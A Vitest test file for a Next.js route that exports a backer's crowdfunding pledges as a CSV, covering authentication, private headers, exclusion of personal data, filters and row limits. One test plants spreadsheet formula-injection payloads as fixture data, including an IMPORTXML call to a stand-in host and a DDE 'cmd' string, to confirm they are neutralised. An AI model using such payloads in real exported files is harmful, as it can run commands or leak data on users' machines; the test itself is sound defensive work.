import { NextRequest } from "next/server"
import { beforeEach, describe, expect, it, vi } from "vitest"

import { BACKER_PLEDGES_CSV_HEADERS, BACKER_PLEDGES_MAX_ROWS } from "@/lib/backer-pledges-hub"
import { fakeDb, op, type Call, type Handler } from "@/test/fake-db"

const USER = "11111111-1111-4111-8111-111111111111"
const CAMP_PUB = "22222222-2222-4222-8222-222222222221"
const CAMP_SUSP = "22222222-2222-4222-8222-222222222222"
const TIER_1 = "33333333-3333-4333-8333-333333333331"

const state = vi.hoisted(() => ({
  session: null as { user: { id: string; email: string | null; name: string | null }; accessToken: string } | null,
  handler: (() => undefined) as Handler,
  calls: [] as Call[],
  tokens: [] as (string | undefined)[],
  dbServiceCalls: 0,
}))

vi.mock("@/lib/auth/session", () => ({
  getSession: vi.fn(async () => state.session),
}))
vi.mock("@/lib/supabase", () => ({
  dbAs: (token?: string) => {
    state.tokens.push(token)
    return fakeDb((call) => state.handler(call), state.calls)
  },
  dbService: () => {
    state.dbServiceCalls += 1
    throw new Error("dbService must NEVER be called in /quan-ly/ung-ho/export")
  },
}))

const { GET, dynamic } = await import("./route")

function makeRequest(query = "") {
  return new NextRequest(`https://give.vn/quan-ly/ung-ho/export${query ? `?${query}` : ""}`)
}

function expectAllSixPrivateHeaders(res: Response) {
  expect(res.headers.get("cache-control")).toBe("private, no-store, max-age=0")
  expect(res.headers.get("pragma")).toBe("no-cache")
  expect(res.headers.get("vary")).toBe("Cookie")
  expect(res.headers.get("x-content-type-options")).toBe("nosniff")
  expect(res.headers.get("referrer-policy")).toBe("no-referrer")
  expect(res.headers.get("x-robots-tag")).toBe("noindex, nofollow")
}

function makeDbPledge(id: string, overrides: Record<string, unknown> = {}) {
  return {
    id,
    kind: "pledge",
    campaign_id: CAMP_PUB,
    reference_code: "GVPLG0001",
    intended_amount: 500_000,
    received_amount: 500_000,
    status: "paid",
    is_anonymous: false,
    payment_due_at: "2026-12-01T17:00:00.000Z",
    refund_due_at: null,
    fulfillment_status: "shipped",
    fulfillment_note: "GHN-123456",
    fulfillment_updated_at: "2026-12-07T03:00:00.000Z",
    reward_tier_id: TIER_1,
    created_at: "2026-11-20T03:00:00.000Z",
    campaign: {
      slug: "boardgame-viet",
      title: "Boardgame Việt",
      status: "succeeded",
      type: "back",
      asset: "VND",
      ends_at: "2026-11-30T17:00:00.000Z",
      payments_stopped_at: null,
    },
    ...overrides,
  }
}

beforeEach(() => {
  state.session = {
    user: { id: USER, email: "backer@example.vn", name: "Lan" },
    accessToken: "backer-jwt",
  }
  state.calls.length = 0
  state.tokens.length = 0
  state.dbServiceCalls = 0
  state.handler = () => ({ data: [] })
})

describe("GET /quan-ly/ung-ho/export (DOS/Give#453)", () => {
  it("is force-dynamic and returns 401 with all 6 private headers when unauthenticated without touching DB", async () => {
    expect(dynamic).toBe("force-dynamic")
    state.session = null

    const res = await GET(makeRequest())
    expect(res.status).toBe(401)
    expectAllSixPrivateHeaders(res)
    expect(await res.text()).toBe("")
    expect(state.calls).toHaveLength(0)
    expect(state.dbServiceCalls).toBe(0)
  })

  it("returns 401 with all 6 private headers on expired/invalid JWT (PGRST301 / PGRST303)", async () => {
    for (const code of ["PGRST301", "PGRST303"]) {
      state.handler = () => ({ error: { code, message: "JWT rejected" } })
      const res = await GET(makeRequest())
      expect(res.status).toBe(401)
      expectAllSixPrivateHeaders(res)
      expect(await res.text()).toBe("")
    }
  })

  it("fails closed with 503, all 6 private headers, and sanitized error code on DB error", async () => {
    const spy = vi.spyOn(console, "error").mockImplementation(() => {})
    state.handler = () => ({ error: { code: "57014", message: "secret internal sql detail" } })

    const res = await GET(makeRequest())
    expect(res.status).toBe(503)
    expectAllSixPrivateHeaders(res)
    expect(await res.text()).toBe("")
    expect(spy).toHaveBeenCalledWith("backer pledges export failed", "57014")
    spy.mockRestore()
  })

  it("exports UTF-8 BOM, DDE-safe, zero-PII CSV with all 6 headers, X-Export-Filtered, X-Give-Truncated, and gated links", async () => {
    state.handler = (call) => {
      if (call.target === "contributions") {
        return {
          data: [
            makeDbPledge("p-1", {
              reference_code: "GVPAID001",
              status: "paid",
              intended_amount: 500_000,
              received_amount: 500_000,
              fulfillment_status: "shipped",
              fulfillment_note: '=IMPORTXML("https://evil.test","//a")',
              campaign: {
                slug: "boardgame-viet",
                title: "=cmd|'/C calc'!A0",
                status: "succeeded",
                type: "back",
                asset: "VND",
                ends_at: null,
                payments_stopped_at: null,
              },
            }),
            makeDbPledge("p-2", {
              campaign_id: CAMP_SUSP,
              reference_code: "GVAWT0002",
              status: "payment_due",
              intended_amount: 300_000,
              received_amount: 300_000, // non-paid MUST export 0 confirmed
              is_anonymous: true,
              fulfillment_status: null,
              reward_tier_id: null,
              campaign: {
                slug: "tam-dung",
                title: "Dự án tạm dừng",
                status: "suspended",
                type: "back",
                asset: "VND",
                ends_at: null,
                payments_stopped_at: null,
              },
            }),
          ],
        }
      }
      if (call.target === "reward_tiers") {
        return {
          data: [{ id: TIER_1, title: "-2+3+cmd", estimated_delivery: "2027-03-01", requires_shipping: true }],
        }
      }
      return { data: [] }
    }

    const res = await GET(makeRequest())
    expect(res.status).toBe(200)
    expectAllSixPrivateHeaders(res)
    expect(res.headers.get("content-type")).toBe("text/csv; charset=utf-8")
    expect(res.headers.get("content-disposition")).toBe('attachment; filename="give-cam-ket-cua-toi.csv"')
    expect(res.headers.get("x-export-filtered")).toBe("false")
    expect(res.headers.get("x-give-truncated")).toBe("false")
    expect(state.tokens).toEqual(["backer-jwt"])
    expect(state.dbServiceCalls).toBe(0)

    const contribCall = state.calls.find((c) => c.target === "contributions")!
    expect(contribCall.ops).toContainEqual(["eq", "contributor_user_id", USER])
    expect(contribCall.ops).toContainEqual(["eq", "kind", "pledge"])
    const select = String(op(contribCall, "select")?.[0] ?? "")
    expect(select).not.toContain("*")
    for (const pii of [
      "shipping_address",
      "guest_email",
      "guest_name",
      "status_token_hash",
      "organizer_id",
      "review_note",
    ]) {
      expect(select).not.toContain(pii)
    }

    const bytes = new Uint8Array(await res.arrayBuffer())
    expect([...bytes.slice(0, 3)]).toEqual([0xef, 0xbb, 0xbf])
    const body = new TextDecoder("utf-8", { ignoreBOM: true }).decode(bytes)
    const lines = body.slice(1).split("\r\n")
    expect(lines[0]).toBe(BACKER_PLEDGES_CSV_HEADERS.join(","))
    expect(lines).toHaveLength(3)
    expect(lines[1]).toContain("'=cmd|'/C calc'!A0")
    expect(lines[1]).toContain("'-2+3+cmd")
    expect(lines[1]).toContain("'=IMPORTXML")
    expect(lines[1]).toContain(",500000,500000,VND,Đã thanh toán,")
    expect(lines[1]).toContain("/chien-dich/boardgame-viet/sao-ke")
    expect(lines[2]).toContain(",300000,0,VND,Chờ thanh toán,")
    expect(lines[2]).not.toContain("/chien-dich/tam-dung")
  })

  it("applies validated filters and sets X-Export-Filtered: true and suffixed ASCII filename", async () => {
    state.handler = (call) => {
      if (call.target === "contributions") {
        return {
          data: [
            makeDbPledge("p-shipped", { status: "paid", fulfillment_status: "shipped", reference_code: "GVSHIP001" }),
            makeDbPledge("p-delivered", {
              campaign_id: CAMP_SUSP,
              status: "paid",
              fulfillment_status: "delivered",
              reference_code: "GVDEL0002",
            }),
          ],
        }
      }
      if (call.target === "reward_tiers") {
        return { data: [{ id: TIER_1, title: "Bản sớm", estimated_delivery: null, requires_shipping: true }] }
      }
      return { data: [] }
    }

    const res = await GET(makeRequest("status=paid&fulfillment=shipped"))
    expect(res.status).toBe(200)
    expectAllSixPrivateHeaders(res)
    expect(res.headers.get("x-export-filtered")).toBe("true")
    expect(res.headers.get("content-disposition")).toBe(
      'attachment; filename="give-cam-ket-cua-toi-paid-giao-qua-shipped.csv"'
    )
    const text = await res.text()
    expect(text).toContain("GVSHIP001")
    expect(text).not.toContain("GVDEL0002")
  })

  it("sets X-Give-Truncated: false at exact 5,000 rows and true at 5,001 rows", async () => {
    const runWithTotal = async (total: number) => {
      const all = Array.from({ length: total }, (_, idx) =>
        makeDbPledge(`44444444-4444-4444-8444-${String(total - idx).padStart(12, "0")}`, {
          campaign_id: `22222222-2222-4222-8222-${String(idx).padStart(12, "0")}`,
          reference_code: `GV${String(idx).padStart(7, "0")}`,
          status: "pledged",
          reward_tier_id: null,
          fulfillment_status: null,
          created_at: new Date(Date.UTC(2026, 11, 9, 0, 0, 0) - idx * 1000).toISOString(),
        })
      )
      let offset = 0
      state.calls.length = 0
      state.handler = (call) => {
        if (call.target === "contributions") {
          const limit = Number(op(call, "limit")?.[0] ?? 501)
          const slice = all.slice(offset, offset + limit)
          offset += Math.min(limit - 1, slice.length)
          return { data: slice }
        }
        return { data: [] }
      }
      return GET(makeRequest())
    }

    const exact = await runWithTotal(BACKER_PLEDGES_MAX_ROWS)
    expect(exact.status).toBe(200)
    expectAllSixPrivateHeaders(exact)
    expect(exact.headers.get("x-give-truncated")).toBe("false")
    expect((await exact.text()).slice(1).split("\r\n")).toHaveLength(BACKER_PLEDGES_MAX_ROWS + 1)

    const overflow = await runWithTotal(BACKER_PLEDGES_MAX_ROWS + 1)
    expect(overflow.status).toBe(200)
    expectAllSixPrivateHeaders(overflow)
    expect(overflow.headers.get("x-give-truncated")).toBe("true")
    expect((await overflow.text()).slice(1).split("\r\n")).toHaveLength(BACKER_PLEDGES_MAX_ROWS + 1)
  })
})
